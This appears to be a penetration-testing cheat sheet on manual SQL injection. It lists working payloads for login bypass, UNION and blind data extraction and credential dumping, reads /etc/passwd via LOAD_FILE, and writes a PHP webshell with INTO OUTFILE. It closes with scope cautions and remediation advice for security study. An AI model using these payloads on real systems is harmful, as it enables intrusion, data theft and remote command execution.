---
tool: Manual SQL injection
slug: sql-injection
kind: technique
stages: [pre-compromise]
group: web
order: 70
targets: [windows, linux]
category: Auth bypass, UNION, blind and file access
platforms: [web]
services: [mysql, mssql]
ports: [3306, 1433]
tags: [sqli, union, blind, error-based, authentication-bypass, information_schema, sqlmap, mariadb, fingerprinting, load_file, outfile, secure_file_priv, file-read, file-write]
attack: [T1190]
summary: Doing by hand what sqlmap automates: break out of the query, bypass a login, pull data with UNION, read it blind when there is no output, enumerate the database through information_schema, and read or write files. The fundamentals that tell you when and how to point sqlmap, or finish the job it cannot.
references:
  - PortSwigger: SQL injection | https://portswigger.net/web-security/sql-injection
  - HackTricks: SQL injection | https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
---

## When to reach for it

Any input that reaches a SQL query. [sqlmap](/cpts/#tool-sqlmap) automates most of this, but you need the manual technique to find the injection, understand what the app allows, and handle cases sqlmap misses or where you cannot run it. Test every parameter, header and cookie, not just the obvious form field.

## Spot it and break out

Send a value that would break the query, then one that fixes it. An error, a changed response or a different row count confirms injection. Try each metacharacter — `'` `"` `#` `;` `)` — and its URL-encoded form (`%27 %22 %23 %3b %29`) when the payload rides in a URL or hits a filter.

```sql
'           -- error or changed behaviour = the input reaches the query
' --        -- comment out the rest (MySQL needs the trailing space: "-- -"; for # in a URL use %23)
1' OR '1'='1 -- always-true
' ORDER BY 5-- -- probe column count (increment until it errors)
```

## Authentication bypass

Make the WHERE clause always true, or comment the password check out:

```sql
admin'--                 -- username field: comment out the password check
admin')-- -              -- same, when the query wraps the field: WHERE (username='admin')
' OR 1=1-- -             -- return the first row (often admin)
admin' OR '1'='1
' OR '1'='1              -- put it in the PASSWORD field too if the username is checked first
```

## UNION-based extraction

Match the column count, find a column that renders, then select data into it:

```sql
' UNION SELECT NULL,NULL,NULL-- -            -- match ORDER BY count
' UNION SELECT 1,2,3-- -                     -- find which numbers print
' UNION SELECT 1,@@version,database()-- -    -- banner + current DB
' UNION SELECT 1,user(),2-- -
```

Fingerprint the DBMS from what comes back: `@@version` returns a MySQL/MariaDB banner (`10.3.22-MariaDB`), `SELECT POW(1,1)` gives `1` where only a number renders, and `SELECT SLEEP(5)` delays only on MySQL/MariaDB — each errors or behaves differently on MSSQL or PostgreSQL.

## Error-based and blind

When output is suppressed, lean on errors, booleans or time:

```sql
-- error-based (MySQL): data comes back in the error text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
-- boolean blind: page differs on true vs false
' AND (SELECT SUBSTRING(database(),1,1))='s'-- -
-- time blind: true sleeps, false does not
' AND IF(1=1,SLEEP(3),0)-- -          -- MySQL
'; WAITFOR DELAY '0:0:3'-- -          -- MSSQL
```

## Enumerate the database

Walk `information_schema` to list databases, tables and columns, then dump:

```sql
' UNION SELECT 1,schema_name,3 FROM information_schema.schemata-- -
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema='app'-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,concat(username,0x3a,password),3 FROM users-- -
```

## Read and write files

First check you can: you need the `FILE` privilege, and for a write the `secure_file_priv` variable must be empty (a path limits you to that directory; `NULL` blocks file I/O entirely — MySQL defaults to the restricted `/var/lib/mysql-files`, MariaDB defaults to empty):

```sql
' UNION SELECT 1,user(),super_priv FROM mysql.user-- -                 -- who am I, superuser? (Y)
' UNION SELECT 1,grantee,privilege_type FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -   -- is FILE listed?
' UNION SELECT 1,variable_name,variable_value FROM information_schema.global_variables WHERE variable_name='secure_file_priv'-- -
```

With `FILE` and a writable path you can read config or source, or drop a webshell under the web root (find the root by `LOAD_FILE`-ing `/etc/apache2/apache2.conf`, or fuzz it):

```sql
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT 1,LOAD_FILE('/var/www/html/search.php'),3-- -          -- leak app source (view it with Ctrl+U)
' UNION SELECT 1,'<?php system($_REQUEST[0]); ?>',3 INTO OUTFILE '/var/www/html/sh.php'-- -
```

Hand the confirmed parameter to sqlmap to finish quickly: `sqlmap -r request.txt -p id --dump`.

## Notes

SQL injection reads, changes and sometimes destroys data, and a file write lands a shell, so it is high-impact: test only in scope, avoid `OR 1=1` UPDATE/DELETE on live data, and treat any dumped credentials or data as sensitive engagement loot. `--batch` and blind automation still hit the database hard, so mind the target's stability. For the report's fix: parameterised queries (prepared statements) are the real remediation; input validation and escaping (`mysqli_real_escape_string`), a least-privilege DB account (never run the app as `root`/DBA), and a WAF are defence in depth, not substitutes.
